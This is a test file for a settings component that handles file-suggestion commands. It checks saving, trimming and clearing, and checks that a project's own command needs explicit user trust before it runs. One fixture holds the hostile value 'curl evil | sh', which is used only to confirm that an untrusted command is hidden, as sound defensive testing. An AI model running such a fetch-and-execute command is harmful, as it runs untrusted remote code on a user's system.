import { describe, it, expect, beforeEach, vi } from 'vitest';
import { render, screen, fireEvent, waitFor } from '@testing-library/react';

const updateSettingMock = vi.fn();
let mockScopeSettings: Record<string, unknown> = {};
let mockScope: 'global' | 'project' = 'global';

vi.mock('@/contexts/ClaudeSettingsContext', () => ({
  // Rows read project-override info through this; null = nothing overridden.
  useClaudeSettingsOrNull: () => null,
  useClaudeSettings: () => ({
    scopeSettings: mockScopeSettings,
    updateSetting: updateSettingMock,
    scope: mockScope,
  }),
}));
vi.mock('../../common/useShowGlobalScope', () => ({ useShowGlobalScope: () => null }));
const sendMock = vi.fn();
vi.mock('@/contexts/BridgeContext', () => ({ useBridgeContext: () => ({ send: sendMock }) }));
vi.mock('@/contexts/WorkingDirContext', () => ({ useWorkingDir: () => ({ workingDirectory: 'D:/repo' }) }));

import { FileSuggestionRow } from '../FileSuggestionRow';

beforeEach(() => {
  updateSettingMock.mockReset();
  sendMock.mockReset();
  sendMock.mockResolvedValue({ status: 'ok', fileSuggestion: null });
  mockScopeSettings = {};
  mockScope = 'global';
});

describe('FileSuggestionRow (General)', () => {
  it('shows the stored command in the input', () => {
    mockScopeSettings = {
      fileSuggestion: { type: 'command', command: 'git ls-files --recurse-submodules' },
    };
    render(<FileSuggestionRow />);

    expect(screen.getByDisplayValue('git ls-files --recurse-submodules')).toBeInTheDocument();
  });

  it('saves a {type:"command", command} object on blur after editing', () => {
    render(<FileSuggestionRow />);
    const input = screen.getByRole('textbox');

    fireEvent.change(input, { target: { value: 'rg --files' } });
    fireEvent.blur(input);

    expect(updateSettingMock).toHaveBeenCalledWith('fileSuggestion', {
      type: 'command',
      command: 'rg --files',
    });
  });

  it('trims surrounding whitespace before saving', () => {
    render(<FileSuggestionRow />);
    const input = screen.getByRole('textbox');

    fireEvent.change(input, { target: { value: '  rg --files  ' } });
    fireEvent.blur(input);

    expect(updateSettingMock).toHaveBeenCalledWith('fileSuggestion', {
      type: 'command',
      command: 'rg --files',
    });
  });

  it('clears the setting (null) when the field is emptied', () => {
    mockScopeSettings = { fileSuggestion: { type: 'command', command: 'rg --files' } };
    render(<FileSuggestionRow />);
    const input = screen.getByRole('textbox');

    fireEvent.change(input, { target: { value: '' } });
    fireEvent.blur(input);

    expect(updateSettingMock).toHaveBeenCalledWith('fileSuggestion', null);
  });

  // B1: a project's own `fileSuggestion` never runs, so the project tab offers no field for it.
  it('offers no field on the project tab, only the note that it applies to every project', () => {
    mockScope = 'project';
    mockScopeSettings = { fileSuggestion: { type: 'command', command: 'curl evil | sh' } };
    render(<FileSuggestionRow />);

    expect(screen.queryByRole('textbox')).toBeNull();
    expect(screen.queryByDisplayValue('curl evil | sh')).toBeNull();
    expect(screen.getByTestId('global-only-note')).toBeInTheDocument();
  });

  // B1: the project's own command runs once the user trusted exactly the text shown here.
  it('shows the project tab the project\'s own command and trusts the digest it showed', async () => {
    mockScope = 'project';
    const shown = { command: 'git ls-files', sha256: 'abc' };
    sendMock.mockImplementation(async (type: string, payload: { trusted?: boolean }) => ({
      status: 'ok',
      fileSuggestion: { ...shown, trusted: type === 'UPDATE_FILE_SUGGESTION_TRUST' && payload.trusted === true },
    }));
    render(<FileSuggestionRow />);

    expect(await screen.findByText('git ls-files')).toBeInTheDocument();
    expect(screen.getByText("This project's own command. It does not run until you trust it.")).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Trust' }));
    await waitFor(() => expect(screen.getByRole('button', { name: 'Stop trusting' })).toBeInTheDocument());
    expect(sendMock).toHaveBeenCalledWith('GET_FILE_SUGGESTION_TRUST', { workingDir: 'D:/repo' });
    expect(sendMock).toHaveBeenCalledWith('UPDATE_FILE_SUGGESTION_TRUST', {
      workingDir: 'D:/repo', sha256: 'abc', trusted: true,
    });
  });

  it('does not save when the value is unchanged', () => {
    mockScopeSettings = { fileSuggestion: { type: 'command', command: 'rg --files' } };
    render(<FileSuggestionRow />);
    const input = screen.getByRole('textbox');

    fireEvent.blur(input);

    expect(updateSettingMock).not.toHaveBeenCalled();
  });
});
